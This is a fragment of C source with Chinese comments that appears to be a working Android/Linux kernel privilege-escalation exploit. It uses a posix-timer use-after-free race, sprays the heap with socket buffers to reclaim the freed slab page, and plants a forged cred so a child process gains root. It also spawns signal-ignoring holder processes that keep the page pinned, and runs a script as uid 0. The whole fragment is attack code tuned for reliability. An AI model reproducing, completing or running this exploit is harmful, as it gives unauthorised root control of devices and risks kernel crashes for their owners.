			"[spray] geom=bucket %s obj=%zu slab=%zu(%zu pages) order=%u objs=%u prob=1/%u wlen=%zu\n",
			pick.name, pick.objsz, pick.slab, pick.pages, pick.order,
			pick.objs, pick.objs * (unsigned)(pick.slab / KO_SLAB_SIZE),
			dflt);
	} else {
		/* slabinfo 读不到：退回可以版的 8K 几何 */
		dflt = KO_SLAB_SIZE;
		dprintf(STDOUT_FILENO,
			"[spray] geom=bucket slabinfo unreadable, fallback wlen=%zu\n",
			dflt);
	}
	if (!dflt)
		dflt = KO_SLAB_SIZE;
	wlen = env_ul("SKROOT_WLEN", dflt);
	if (wlen != dflt)
		dprintf(STDOUT_FILENO, "[spray] SKROOT_WLEN overrides to %zu\n",
			wlen);
	/*
	 * 轮数/次数两套几何共用：真正封顶的是下面的 budget（按字节），不是次数。
	 * 老版 10×1000×8192 ≈ 80MB；16k 桶 10×1000×16000 = 160MB，会在
	 * 5000 笔左右被 budget 截住，正好覆盖同样的 80MB 常驻。
	 *
	 * 这里曾把 bucket 收成 3×256（12MB），只有老版的 1/6，抢页概率同步掉
	 * 到 1/6 —— 这是漏改，别再来一次。
	 */
	rounds = (int)env_ul("SKROOT_ROUNDS", 10);
	sends = (int)env_ul("SKROOT_SENDS", 1000);
	/*
	 * 常驻内核内存预算。老版是 10000×8192 ≈ 80MB；换成 16k 桶后同样的
	 * 次数会翻到 160MB，手机上有 OOM 风险，所以按字节封顶而不是按次数。
	 */
	budget = env_ul("SKROOT_BUDGET", 80u << 20);

	/*
	 * 与可以版一致：node 装不进这一笔就直接放弃。
	 * 原来是「抬高 wlen 直到装得下」，那会把 kmalloc 请求换到更大的桶，
	 * 和 victim 块永远不是同一块页 —— 白喷一轮还留 leaked zombie。
	 */
	if (node_off + 24 > wlen) {
		dprintf(STDOUT_FILENO,
			"[stream_backfill] node_off=%#x does not fit wlen=%zu\n",
			node_off, wlen);
		return -1;
	}
	/*
	 * __alloc_skb 的真实请求大小：
	 *   skb_head = SKB_DATA_ALIGN(len) + SKB_DATA_ALIGN(sizeof(skb_shared_info))
	 * SKB_DATA_ALIGN 是 64 字节（SMP_CACHE_BYTES）向上取整，SKB_SHINFO 在
	 * init_offsets 里已经对齐过，这里只需对齐 len。用未对齐的 wlen 直接
	 * 加 SKB_SHINFO 会在边界上把 kmalloc 桶/order 算偏一档。
	 */
	skb_head = ((size_t)wlen + 63u) & ~(size_t)63u;
	skb_head += SKB_SHINFO;
	/*
	 * 线性区上界与「这一发 kmalloc 的请求大小」在这里一次定稿，后面只读：
	 *   legacy：linear = wlen - SKB_SHINFO，kmalloc 请求 = wlen
	 *   bucket：linear = wlen（wlen 本身已是 objsz - SKB_SHINFO），请求 = skb_head
	 * 以前这两个式子写在 200 多行之后的告警处，与 wlen 的定稿点离得太远，
	 * 每次改几何都要在两地同步，7808/8192 那次错位就是这种分散的产物。
	 */
	if (use_legacy) {
		lin_end = wlen > SKB_SHINFO ? wlen - SKB_SHINFO : 0;
		alloc_sz = wlen;
	} else {
		lin_end = wlen;
		alloc_sz = skb_head;
	}
	/*
	 * bucket：按**最终** wlen 反推这发分配的 page order。
	 * head 超过 kmalloc 最大 cache（KMALLOC_MAX_CACHE_SIZE = 2×PAGE_SIZE）
	 * 才走 kmalloc_large，order = get_order(head)；否则落 slab，
	 * order 就是桶自己的 pagesperslab（pick.order）。
	 * 放在 wlen 定稿之后，避免 node_off 抬高 / SKROOT_WLEN 覆盖后算错。
	 */
	if (!use_legacy) {
		if (skb_head > (size_t)KO_PAGE_SIZE * 2u) {
			size_t sz = (size_t)KO_PAGE_SIZE;

			while (sz < skb_head) {
				sz <<= 1;
				spray_order++;
			}
			order_known = 1;
		} else if (picked) {
			spray_order = pick.order;
			order_known = 1;
		}
		dprintf(STDOUT_FILENO,
			"[spray] bucket order: head=%zu max_cache=%zu spray_order=%u%s\n",
			skb_head, (size_t)KO_PAGE_SIZE * 2u, spray_order,
			order_known ? "" : " (unchecked)");
	}
	/* 桶对象可能比 victim 块大（16k 桶），pattern 缓冲跟着放大 */
	patsz = wlen > KO_SLAB_SIZE ? wlen : KO_SLAB_SIZE;
	pat = mmap(NULL, patsz, PROT_READ | PROT_WRITE,
		   MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
	if (pat == MAP_FAILED)
		return -1;
	memset(pat, 0, patsz);
	/* R1：模式构造已抽出为 build_stream_pattern（只填 victim 块那 8KB） */
	if (build_stream_pattern(pat, node_off, base, target, victim)) {
		munmap(pat, patsz);
		return -1;
	}
	/* R1：socketpair 建立已抽出为 open_stream_pairs */
	if (open_stream_pairs(big)) {
		munmap(pat, patsz);
		return -1;
	}
	dprintf(STDOUT_FILENO,
		"[stream_backfill] pairs=%d node_base=%#" PRIx64 " off=%#x base_mod4=%u kmalloc_verify=%d\n",
		g_nstream, base, node_off, (unsigned)(base & 3), g_kma_armed);

	memset(&m, 0, sizeof(m));
	m.pfn = base;
	/*
	 * 必须是 tid：mm_page_alloc 的 trace 前缀打的是 current->pid，
	 * 而 reclaim_stream() 就跑在调用线程里（.so 跑在 app 进程里时
	 * tgid != tid，用 getpid() 会让 alloc_seen 永远为 0）。
	 */
	m.pid = (int)syscall(SYS_gettid);
	m.free_cpu = -1;

	clock_gettime(CLOCK_MONOTONIC, &start);
	/*
	 * 预喷涂：调用方刚把 phase 设成 4，child 的 killer 正在 SIGKILL 自己，
	 * victim 页此刻还挂在 RCU 队列上，mm_page_free 要等回调跑完才会出现。
	 *
	 * 旧流程是「ts_wait 等到 free 事件 -> 再开始 write」，从 free 到第一次
	 * 8K 分配之间的空窗实测有 17ms~870ms（poll 唤醒 + 调度 + 别的 CPU 抢），
	 * 足够别人把这张 order-1 页从 buddy 拿走 —— 这就是 page_miss 的来源。
	 *
	 * 现在把喷涂提前到 free 之前：一直保持自己在做 8K kmalloc，页一落进
	 * free_area，紧接着的那次分配就是我们的。写进去的内容本来就是同一份
	 * pat（整页布局与 node_off 无关的字段全部自洽），谁先抢到页都算赢。
	 *
	 * 但 socket 缓冲是有限的（本机实测约 1 万条 skb 就全满，写满后 write
	 * 返回 EAGAIN、不再分配任何页）。所以预喷涂只花 40% 容量，剩下 60%
	 * 必须留给 free 之后那一段，否则真等到 free 时反而没容量可用。
	 */
	int pre_cap = 4000, pre_writes = 0, presock = 0, sock_full = 0;

	/*
	 * bucket 每笔常驻 wlen（16K/32K 桶），4000 笔会吃掉 64~128MB。
	 * 预喷涂按预算 1/4 折算，legacy 保持老版的 4000 不动。
	 */
	if (!use_legacy) {
		size_t cap = (budget / 4u) / (wlen ? wlen : 1u);

		if (cap < 256)
			cap = 256;
		if (cap > 4000)
			cap = 4000;
		pre_cap = (int)cap;
	}
	while (!m.free_seen && pre_writes < pre_cap) {
		for (int i = 0; i < 64; i++) {
			ssize_t n;
			if (presock >= g_nstream) {
				sock_full = 1;
				break;
			}
			n = write(g_stream[presock][0], pat, wlen);
			if (n == (ssize_t)wlen) {
				writes++;
				pre_writes++;
			} else if (++presock >= g_nstream) {
				sock_full = 1;
			}
		}
		/* 顺手收事件：free 很可能就落在这一批写的中间 */
		ts_pump(&g_ts, &m);
		clock_gettime(CLOCK_MONOTONIC, &now);
		if ((now.tv_sec - start.tv_sec) * 1000L +
		    (now.tv_nsec - start.tv_nsec) / 1000000L > 20000)
			break;
		if (sock_full)
			break;
	}
	int freed_in_prespray = m.free_seen;
	/*
	 * RCU 回调在负载/省电状态下可能拖到十几秒才跑；miss 之后的 reap 是
	 * 必崩路径，所以这里宁可等久一点，也不要因为 8s 超时就放弃。
	 */
	if (!m.free_seen && ts_wait(&g_ts, &m, 20000, 10, 1)) {
		dprintf(STDOUT_FILENO, "[stream_backfill] page_freed=0 (timeout)\n");
		close_stream();
		munmap(pat, patsz);
		return -1;
	}
	if (m.free_line[0])
		dprintf(STDOUT_FILENO, "[stream_backfill] free: %s\n", m.free_line);
	dprintf(STDOUT_FILENO,
		"[stream_backfill] page_freed=1 realloced_before_spray=%d prespray=%d freed_in_prespray=%d sock_full=%d\n",
		m.alloc_seen, pre_writes, freed_in_prespray, sock_full);
	/* 喷涂预算从看到 free 之后重新计时，别把等 free 的 8s 算进去 */
	clock_gettime(CLOCK_MONOTONIC, &start);

	/*
	 * order-1 页根本不进 buddy 的全局 free_area：free_the_page() 里
	 * order<=PAGE_ALLOC_COSTLY_ORDER(3) 一律走 free_unref_page()，
	 * 页用 list_add() 插到「执行 free 的那个 CPU」（这里是 rcuop）的
	 * pcp 表头；而 8K 喷涂的 order-1 分配同样只从本 CPU 的 pcp 取。
	 * 所以只要不在 free_cpu 上写，写一万次也碰不到这一页。
	 * pcp 是 LIFO（free 侧头插、alloc 侧取表头），搬到 free_cpu 之后
	 * 的第一次 8K 分配拿到的就是这一页。
	 */
	if (m.free_cpu >= 0) {
		cpu_set_t one;
		CPU_ZERO(&one);
		CPU_SET(m.free_cpu, &one);
		if (sched_setaffinity(0, sizeof(one), &one) == 0) {
			pinned = 1;
			dprintf(STDOUT_FILENO,
				"[stream_backfill] pin free_cpu=%d cpu_now=%d\n",
				m.free_cpu, sched_getcpu());
		} else {
			dprintf(STDOUT_FILENO,
				"[stream_backfill] pin free_cpu=%d failed: %s\n",
				m.free_cpu, strerror(errno));
		}
	}

	/*
	 * 预算：老版本是 10×1000。free 之后少写就少覆盖，多写就在「页已 free、
	 * 还没被我们拿走」的窗口里多待一会。上一版收紧到 768 在本机全 miss，
	 * 所以默认回退老版的次数；真正的上限由 budget 按字节卡住。
	 */
	dprintf(STDOUT_FILENO,
		"[stream_backfill] spray wlen=%zu head=%zu linear=%zu rounds=%d sends=%d budget=%zuMB pre_cap=%d\n",
		wlen, skb_head, lin_end, rounds, sends,
		budget >> 20, pre_cap);
	for (int round = 0; round < rounds && !hit &&
	     (size_t)post_writes * wlen < budget; round++) {
		for (int i = 0, sock = 0; i < sends && !hit; i++) {
			ssize_t n;
			n = write(g_stream[sock][0], pat, wlen);
			if (n == (ssize_t)wlen) {
				writes++;
				post_writes++;
			} else if (++sock >= g_nstream) {
				break;
			}
			/* 写的过程中顺手 pump，alloc/kmalloc 两条记录通常同一批到达 */
			if ((i & 7) == 7)
				ts_pump(&g_ts, &m);
		}
		(void)ts_wait(&g_ts, &m, 60, 10, 0);
		/*
		 * legacy：老版语义，任何 pfn==base 的 alloc 都算命中（4K/8K 上赢的
		 *   那发就是 order=1、出自我们自己 tid 的 8K 分配）。
		 * bucket：必须核对 order，否则 posix_timers_cache 新建 slab 会被
		 *   误判成命中，reap 时 rb_erase 踩活 k_itimer -> panic。
		 */
		hit = use_legacy ? (m.alloc_seen || m.kma_seen)
				 : trace_hit(&m, spray_order, order_known);
		clock_gettime(CLOCK_MONOTONIC, &now);
		if (now.tv_sec - start.tv_sec > 10)
			break;
	}
	/* 恢复原亲和性：pin 只服务于看到 free 之后那几笔 8K 分配 */
	if (pinned && have_aff)
		sched_setaffinity(0, sizeof(saved_aff), &saved_aff);
	write_file(TRACE "/tracing_on", "0\n");
	if (hit)
		dprintf(STDOUT_FILENO,
			"[stream_backfill] hit pfn=%#" PRIx64 " kmalloc=%d order=%d bytes_alloc=%" PRIu64 "\n",
			base, m.kma_seen, m.alloc_order, m.kma_bytes);
	if (m.alloc_line[0])
		dprintf(STDOUT_FILENO, "[stream_backfill] alloc: %s\n", m.alloc_line);
	if (m.kma_line[0])
		dprintf(STDOUT_FILENO, "[stream_backfill] kmalloc: %s\n", m.kma_line);
	if (use_legacy && hit && !m.kma_seen && m.alloc_order >= 0 &&
	    (uint32_t)m.alloc_order != KO_KITIMER_SLAB_ORDER)
		dprintf(STDOUT_FILENO,
			"[stream_backfill] warn: hit order=%d, kitimer order=%u\n",
			m.alloc_order, KO_KITIMER_SLAB_ORDER);
	/* lin_end / alloc_sz 已在 skb_head 定稿处算好，这里只做告警判断 */
	if (m.kma_seen && m.kma_bytes == (uint64_t)alloc_sz &&
	    node_off + (g_plant_cred ? CRED_PLANT_SIZE : 24) > lin_end)
		dprintf(STDOUT_FILENO,
			"[stream_backfill] warn: skb linear area ends at %zu, off=%#x may be truncated\n",
			wlen, node_off);
	if (!hit) {
		dprintf(STDOUT_FILENO,
			"[stream_backfill] miss: self_tid=%d allocs=%d self=%d base=%d o0=%d o1=%d o2=%d o3=%d any_hi=%d\n",
			m.pid, m.alloc_n, m.self_n, m.base_n,
			m.self_ord[0], m.self_ord[1], m.self_ord[2], m.self_ord[3],
			m.ord1_any);
		if (m.self_hi_line[0])
			dprintf(STDOUT_FILENO, "[stream_backfill] self_hi: %s\n",
				m.self_hi_line);
		if (m.self_line[0])
			dprintf(STDOUT_FILENO, "[stream_backfill] self_alloc: %s\n",
				m.self_line);
		dprintf(STDOUT_FILENO, "[stream_backfill] first_alloc: %s\n",
			m.alloc_sample[0] ? m.alloc_sample : "(none)");
	}
	dprintf(STDOUT_FILENO, "[stream_backfill] writes=%d hit=%d\n", writes, hit);
	/* hit/miss 与 pfn 先落盘：接下来的 waitpid 可能是最后一次 syscall */
	log_sync();
	munmap(pat, patsz);
	if (!hit)
		close_stream();
	return hit ? 0 : -1;
}

static int one_uaf(uint64_t target)
{
	struct timespec c0, c1;
	long cms;
	clock_gettime(CLOCK_MONOTONIC, &c0);
	pid_t child;
	int code, status = 0, nptr, trace_rc;
	uint64_t victim;
	atomic_store_explicit(&g_go, 0, memory_order_relaxed);
	atomic_store_explicit(&g_stop, 0, memory_order_relaxed);
	atomic_store_explicit(&g_lockers, 0, memory_order_relaxed);
	atomic_store_explicit(&g_exec_tid, 0, memory_order_relaxed);
	atomic_store_explicit(&ipc->phase, 0, memory_order_relaxed);
	atomic_store_explicit(&ipc->timers_ready, 0, memory_order_relaxed);
	ipc->exec_tid = 0;
	ipc->nhelpers = 0;
	child = fork();
	if (child < 0)
		return -1;
	if (child == 0) {
		rename_self_comm();	/* fork 已继承，这里显式再设一次以免父进程改名失败 */
		if (g_wake[0] >= 0)
			close(g_wake[0]);
		if (g_wake[1] >= 0)
			close(g_wake[1]);
		if (g_report[0] >= 0)
			close(g_report[0]);
		if (g_report[1] >= 0)
			close(g_report[1]);
		child_race();
	}
	if (wait_phase(1)) {
		dprintf(STDOUT_FILENO, "[uaf] child never readied phase=%d\n", atomic_load_explicit(&ipc->phase, memory_order_acquire));
		kill(child, SIGKILL);
		stop_helpers();
		waitpid(child, NULL, 0);
		return -1;
	}
	trace_rc = write_file(TRACE "/buffer_size_kb", "16384\n");
	if (!trace_rc && !KO_TIMER_ALLOC_PROBE_OFF)
		trace_rc = arm_kmem_cache_alloc() || trace_off_on();
	if (trace_rc) {
		kill(child, SIGKILL);
		stop_helpers();
		return -1;
	}
	atomic_store_explicit(&ipc->phase, 2, memory_order_release);
	if (wait_timers_ready(1)) {
		dprintf(STDOUT_FILENO, "[uaf] dummy timers not created\n");
		kill(child, SIGKILL);
		stop_helpers();
		waitpid(child, NULL, 0);
		return -1;
	}
	/*
	 * 前 1024 个 dummy 已建完；采集窗口开在 armed timer 之前。
	 * tracepoint 路径清 trace；kprobe 路径在这里才装 probe，
	 * 所以两边窗口里都只有 armed 这一条 do_timer_create 记录。
	 */
	if (KO_TIMER_ALLOC_PROBE_OFF) {
		if (kprobe_timer_probe_begin(&g_ksession)) {
			dprintf(STDOUT_FILENO, "[uaf] kprobe begin failed\n");
			kill(child, SIGKILL);
			stop_helpers();
			waitpid(child, NULL, 0);
			return -1;
		}
	} else if (trace_reset_window()) {
		dprintf(STDOUT_FILENO, "[uaf] trace reset failed errno=%d\n", errno);
		kill(child, SIGKILL);
		stop_helpers();
		waitpid(child, NULL, 0);
		return -1;
	}
	atomic_store_explicit(&ipc->timers_ready, 2, memory_order_release);
	if (wait_timers_ready(3)) {
		dprintf(STDOUT_FILENO, "[uaf] armed timer was not created\n");
		write_file(TRACE "/tracing_on", "0\n");
		/*
		 * begin 已经成功，这条路径不经过 collect，必须显式拆探针：
		 * 否则 p:cve98260_<pid>/probe_* 和 rss_stat 上的 enable_event
		 * 会永久留在 tracefs（下次运行的 4096 条记录里就会混进来）。
		 * abort 在非 kprobe profile 下是空操作。
		 */
		(void)kprobe_timer_probe_abort(&g_ksession);
		/* tracepoint 路径同理：armed 的 kmem_cache_alloc 还开着，
		 * 不关会让下一轮窗口里混进上一轮 child 的记录。 */
		if (!KO_TIMER_ALLOC_PROBE_OFF)
			disarm_kmem_cache_alloc();
		kill(child, SIGKILL);
		stop_helpers();
		waitpid(child, NULL, 0);
		return -1;
	}
	if (KO_TIMER_ALLOC_PROBE_OFF) {
		if (kprobe_timer_probe_collect(&g_ksession, (long)ipc->exec_tid,
					       g_all,
					       (int)(sizeof(g_all) / sizeof(g_all[0])),
					       &nptr)) {
			kill(child, SIGKILL);
			stop_helpers();
			waitpid(child, NULL, 0);
			return -1;
		}
		g_all_n = nptr;
		if (nptr != 1) {
			dprintf(STDOUT_FILENO, "[uaf] kprobe captured=%d\n", nptr);
			kill(child, SIGKILL);
			stop_helpers();
			waitpid(child, NULL, 0);
			return -1;
		}
		victim = g_all[0];
		dprintf(STDOUT_FILENO,
			"[uaf] kprobe captured=%d chosen=%#" PRIx64 " tid=%d\n",
			nptr, victim, ipc->exec_tid);
		log_sync();
	} else {
		write_file(TRACE "/tracing_on", "0\n");
		/*
		 * 选错页的失败路径是 release_task 里 rb_erase 已释放页 -> 必崩；
		 * 这里 n != 1 就在 phase 4 之前杀 child：it_pid 仍有效，
		 * exit_itimers 会正常把 node 从树里摘掉，是安全失败。
		 */
		if (collect_armed(ipc->exec_tid, &nptr, &victim)) {
			/*
			 * 与成功路径（下面 disarm_kmem_cache_alloc() 那处）对称：
			 * 失败也必须把事件拆掉。否则 rss_stat 上那条还没被消费的
			 * enable_event 会一直挂着，下一次 arm 是叠在脏状态上，
			 * 连续失败几次之后 captured 就再也回不来。
			 */
			disarm_kmem_cache_alloc();
			kill(child, SIGKILL);
			stop_helpers();
			waitpid(child, NULL, 0);
			return -1;
		}
	}
	/* 放行 child 补齐剩余 1023 个 dummy；它们不会再进采集窗口 */
	atomic_store_explicit(&ipc->timers_ready, 4, memory_order_release);
	if (wait_phase(3)) {
		dprintf(STDOUT_FILENO, "[uaf] timers not fully created\n");
		write_file(TRACE "/tracing_on", "0\n");
		kill(child, SIGKILL);
		stop_helpers();
		waitpid(child, NULL, 0);
		return -1;
	}
	/*
	 * cred 布局放不下时，必须在 phase 4 之前放弃：此时 child 还没 exec，
	 * it_pid 仍有效，kill 后 exit_itimers 会正常摘掉 timer；如果等到
	 * reclaim_stream() 里 build_stream_pattern 才失败，child 已经 exec，
	 * 只会白白多一个 leaked zombie。
	 */
	if (g_plant_cred) {
		unsigned cred_off = (unsigned)((victim + KITIMER_NODE) & KO_SLAB_MASK) +
				    CVE98260_CRED_NODE_DELTA;
		if (cred_off + CRED_PLANT_SIZE > KO_SLAB_SIZE) {
			dprintf(STDOUT_FILENO,
				"[cred] node off=%#x does not fit, retry\n", cred_off);
			kill(child, SIGKILL);
			stop_helpers();
			waitpid(child, NULL, 0);
			return -1;
		}
	}
	/* kprobe 已在 collect 阶段拆除；tracepoint 路径要在这里显式关掉 */
	if (!KO_TIMER_ALLOC_PROBE_OFF)
		disarm_kmem_cache_alloc();
	/*
	 * 回收侧的 trace 必须在 phase 4 之前打开：exec/退出可能在 parent 写完
	 * tracefs 之前就把 timer 页还给 buddy，晚开就会漏掉 mm_page_free。
	 */
	if (reclaim_trace_begin()) {
		reclaim_trace_end();
		kill(child, SIGKILL);
		stop_helpers();
		waitpid(child, NULL, 0);
		return -1;
	}
	atomic_store_explicit(&ipc->phase, 4, memory_order_release);
	if (g_plant_cred)
		/* 与 build_stream_pattern 的 cred 摆放保持一致 */
		g_cred_kva = victim + KITIMER_NODE + CVE98260_CRED_NODE_DELTA;
	if (reclaim_stream(victim, target)) {
		clock_gettime(CLOCK_MONOTONIC, &c1); cms = (c1.tv_sec - c0.tv_sec) * 1000 + (c1.tv_nsec - c0.tv_nsec) / 1000000;
		dprintf(STDOUT_FILENO, "[cycle] ms=%ld result=page_miss\n", cms);
		dprintf(STDOUT_FILENO, "[uaf] page miss, hold or reap child\n");
		log_sync();
		/*
		 * 只有 CLD_EXITED 才能安全 reap：exec 的 begin_new_exec 已经跑过
		 * posix_cpu_timers_exit，timer 树是空的。
		 *
		 * CLD_KILLED 可能是 race hit：armed timer 的 node 还挂在已释放/被
		 * 复用的页上，release_task -> rb_erase 必踩 SLUB freelist。此时
		 * 不 reap，把 zombie 留给父进程；父进程不能退出（下面的
		 * hold_leaked_zombies），否则 zombie reparent 给 init 一样会崩。
		 */
		code = wait_zombie(child, &status);
		if (code == CLD_EXITED) {
			(void)waitpid(child, &status, 0);
			dprintf(STDOUT_FILENO,
				"[uaf] page miss, safe-reaped exited child=%d status=%d\n",
				child, status);
		} else {
			g_leaked_zombies++;
			dprintf(STDOUT_FILENO,
				"[uaf] leaked zombie pid=%d code=%d status=%d\n",
				child, code, status);
			log_sync();
		}
		reclaim_trace_end();
		stop_helpers();
		return -1;
	}
	reclaim_trace_end();
	code = wait_zombie(child, &status);
	dprintf(STDOUT_FILENO, "[uaf] child=%d code=%d status=%d\n",
		child, code, status);
	if (waitpid(child, &status, 0) < 0)
		return -1;
	clock_gettime(CLOCK_MONOTONIC, &c1); cms = (c1.tv_sec - c0.tv_sec) * 1000 + (c1.tv_nsec - c0.tv_nsec) / 1000000;
	dprintf(STDOUT_FILENO, "[cycle] ms=%ld result=ok\n", cms);
	log_sync();
	dprintf(STDOUT_FILENO, "[uaf] reaped status=%d\n", status);
	/*
	 * cred 阶段（g_plant_cred=1）不能在这里关 socket：fake cred 就放在
	 * 这次 reclaim 的页里，子进程 task->cred 指着它。保留 g_stream，
	 * 下一轮 open_stream_pairs 覆盖数组时旧 fd 泄漏但仍持有页。
	 */
	if (!g_plant_cred)
		destroy_rings();
	stop_helpers();
	if (!WIFSIGNALED(status) || WTERMSIG(status) != SIGKILL) {
		dprintf(STDOUT_FILENO, "[uaf] reap was not SIGKILL\n");
		return -1;
	}
	return 0;
}

/*
 * 有 leaked zombie 时父进程绝不能退出：一旦退出，zombie reparent 给 init，
 * init 的 release_task 会在已释放 node 上跑 rb_erase，照样 panic。
 * app 的超时不杀 native 进程（Kotlin 里 left alive on purpose），所以这里
 * pause 是最安全的失败/成功收尾。
 */
static void hold_leaked_zombies(const char *where)
{
	if (g_leaked_zombies <= 0 && !g_hold_for_cred)
		return;
	dprintf(STDOUT_FILENO,
		"[uaf] %s: %d leaked zombie(s), cred_hold=%d, parent stays resident\n",
		where, g_leaked_zombies, g_hold_for_cred);
	log_sync();
	/*
	 * 驻留之前先脱离终端会话，并忽略所有"客气"的终止信号。
	 *
	 * adb 断开 / 外层 sh 退出会给前台进程组发 SIGHUP，默认动作就是死；一死
	 * 这些 zombie 就 reparent 给 init，release_task 会对 node 指向的页跑
	 * rb_erase —— 页还在（页保管者顶着 fd）时只是写脏我们自己的 skb，
	 * 页不在时就是踩别人。少死一次就少一次踩雷的机会。
	 * SIGKILL 拦不住，那种情况只能靠页保管者兜底。
	 */
	(void)setsid();
	(void)prctl(PR_SET_PDEATHSIG, 0, 0, 0, 0);
	signal(SIGHUP, SIG_IGN);
	signal(SIGINT, SIG_IGN);
	signal(SIGQUIT, SIG_IGN);
	signal(SIGTERM, SIG_IGN);
	signal(SIGPIPE, SIG_IGN);
	for (;;)
		pause();
}

/*
 * 页保管者（内建，不设开关）。
 *
 * fake cred 落在 reclaim_stream 抢到的那块 kmalloc-8k 页里，钉住它的不是
 * mlockall（那只能锁用户页），而是 g_stream 这 64 对 socket 的 skb 引用。
 * 在此之前这些 fd 只存在于 exploit 主进程：主进程一旦被 SIGKILL（lmkd /
 * force-stop / 手动 kill），页立刻回 buddy，cred child 的 task->cred 变成
 * 悬空指针，下一次内核解引用就是未定义行为。
 *
 * 这里在 install 确认之后 fork 一个保管者（可多代，见下面的 MAX_PAGE_HOLDERS）：
 *   - fork 天然复制 fd 表，socket 引用 +1。不需要 SCM_RIGHTS，更不需要让
 *     带着 fake cred 的进程再执行 recvmsg/fd_install 这类会走 LSM 的系统
 *     调用（每多一次系统调用就多一次踩到悬空 cred 的机会）；
 *   - 它的 cred 是 copy_creds() 复制出来的真实对象，与伪造 cred 无关，被杀
 *     也不会触发 __put_cred() 里的 BUG_ON；
 *   - setsid + 忽略 HUP/TERM + stdio 指 /dev/null，之后只剩 pause()。
 *
 * 于是页的引用从「主进程一份」变成「主进程 + 保管者两份」，任意一方被杀页都
 * 不会释放。
 *
 * 注意它只解决「页」这一条链。leaked zombie 是另一条独立链：zombie 只有在
 * 主进程活着时才不会被 init 回收，所以主进程仍然必须驻留，见
 * hold_leaked_zombies()。
 */
/*
 * 每轮 hit 都会让 open_stream_pairs() 换一批 fd，旧 fd 泄漏但继续钉着页；
 * 保管者只复制「fork 那一刻」的 fd 表，所以要分代叠加：每一代都把此前所有
 * hit 轮的 fd 带上，最后一代覆盖全部。上限 3 代，避免每轮都多出一个进程。
 */
#define MAX_PAGE_HOLDERS 3
static pid_t g_page_holder_pid = -1;
static int g_page_holders;

static void spawn_page_holder(void)
{
	pid_t pid;

	if (g_page_holders >= MAX_PAGE_HOLDERS || g_nstream <= 0)
		return;
	pid = fork();
	if (pid < 0) {
		dprintf(STDOUT_FILENO, "[hold] fork failed errno=%d\n", errno);
		return;
	}
	if (pid == 0) {
		(void)setsid();
		signal(SIGHUP, SIG_IGN);
		signal(SIGTERM, SIG_IGN);
		signal(SIGPIPE, SIG_IGN);
		/* 管道端不留在手里，否则 cred child 那边永远等不到 EOF */
		if (g_wake[0] >= 0)
			close(g_wake[0]);
		if (g_wake[1] >= 0)
			close(g_wake[1]);
		if (g_report[0] >= 0)
			close(g_report[0]);
		if (g_report[1] >= 0)
			close(g_report[1]);
		g_wake[0] = g_wake[1] = g_report[0] = g_report[1] = -1;
		/* 驱动按 comm 认进程：保管者必须和整棵树同名，不许再出现
		 * skroot_hold 这种别名。fork 已经继承了一份，这里显式再设一次
		 * 防止父进程改名失败时子进程还是旧名字。 */
		rename_self_comm();
		close(STDIN_FILENO);
		close(STDOUT_FILENO);
		close(STDERR_FILENO);
		(void)open("/dev/null", O_RDONLY);
		(void)open("/dev/null", O_WRONLY);
		(void)open("/dev/null", O_WRONLY);
		for (;;)
			pause();
	}
	g_page_holder_pid = pid;
	g_page_holders++;
	dprintf(STDOUT_FILENO, "[hold] page holder #%d pid=%d streams=%d\n",
		g_page_holders, (int)pid, g_nstream);
}

static volatile int g_daemon_mode = 0;
/* The one-shot script runner is forked exactly once, the first time the
 * escalation is confirmed. Guarding it matters: ask_child() re-enters this code
 * on every poll, and a second runner would run the root script twice. */
static int g_runner_forked = 0;
/* cred child -> runner handshake: one byte once the exploit has finished. */
static int g_script_trig[2] = { -1, -1 };

static int purge_tmp_dir(int verbose)
{
	DIR *d;
	struct dirent *de;
	char p[sizeof(TMP_DIR) + 256];
	int n = 0;

	d = opendir(TMP_DIR);
	if (!d)
		return 0;
	while ((de = readdir(d)) != NULL) {
		if (!strcmp(de->d_name, ".") || !strcmp(de->d_name, ".."))
			continue;
		snprintf(p, sizeof(p), "%s/%s", TMP_DIR, de->d_name);
		if (unlink(p) == 0)
			n++;
		else if (verbose)
			dprintf(STDOUT_FILENO, "[tmp] unlink %s: %s\n", p, strerror(errno));
	}
	closedir(d);
	if (rmdir(TMP_DIR) == 0) {
		if (verbose)
			dprintf(STDOUT_FILENO, "[tmp] removed %s (%d tmp file%s)\n",
				TMP_DIR, n, n == 1 ? "" : "s");
	} else if (verbose) {
		dprintf(STDOUT_FILENO, "[tmp] rmdir %s: %s\n", TMP_DIR, strerror(errno));
	}
	if (verbose)
		log_sync();
	return n;
}

/*
 * 必须在提权前调用（主进程此时还是 ruid=euid=2000）：mkdir 出来的目录属主
 * 才是 2000，mksh 的 access(W_OK|X_OK) 才认。上一轮被强杀可能留下 root 属主
 * 的目录，先清掉重建。
 */
static void prepare_tmp_dir(void)
{
	if (mkdir(TMP_DIR, 0700) < 0) {
		if (errno != EEXIST) {
			dprintf(STDOUT_FILENO, "[tmp] mkdir %s: %s\n", TMP_DIR, strerror(errno));
			return;
		}
		purge_tmp_dir(0);
		if (mkdir(TMP_DIR, 0700) < 0) {
			dprintf(STDOUT_FILENO, "[tmp] mkdir %s: %s\n", TMP_DIR, strerror(errno));
			return;
		}
	}
	if (access(TMP_DIR, W_OK | X_OK) < 0)
		dprintf(STDOUT_FILENO,
			"[tmp] %s not writable for ruid=%u: %s, heredoc falls back to /data/local/tmp\n",
			TMP_DIR, (unsigned)getuid(), strerror(errno));
	else
		dprintf(STDOUT_FILENO, "[tmp] TMPDIR -> %s (0700 uid=%u)\n",
			TMP_DIR, (unsigned)getuid());
	log_sync();
}

/*
 * Dedicated task that waits for the "exploit finished" byte, then execs
 * g_root_script_path as uid 0. It must be a separate process: the task carrying
 * the forged cred may only pause(), while fork() hands this child a real cred copy.
 */
static void root_script_runner(int trigger_fd)
{
	char go;
	sigset_t none;

	/* cred_child() blocks every signal and sets MCL_FUTURE; both would leak
	 * into the script through execve, so undo them here. */
	sigemptyset(&none);
	sigprocmask(SIG_SETMASK, &none, NULL);
	(void)munlockall();
	/*
	 * 同理：uaf_plant_main 为了扛住写死管道才把 SIGPIPE 设成 SIG_IGN，
	 * 而 SIG_IGN 会被 fork/execve 继承。root 脚本里 "cmd | head" 这类用法
	 * 一旦继承了它，写端就只会拿到 EPIPE 而不是被 SIGPIPE 收掉，
	 * 循环里 echo 的脚本会空转。脚本跑的是用户代码，恢复默认语义。
	 */
	signal(SIGPIPE, SIG_DFL);

	if (read(trigger_fd, &go, 1) != 1)
		_exit(0);
	close(trigger_fd);
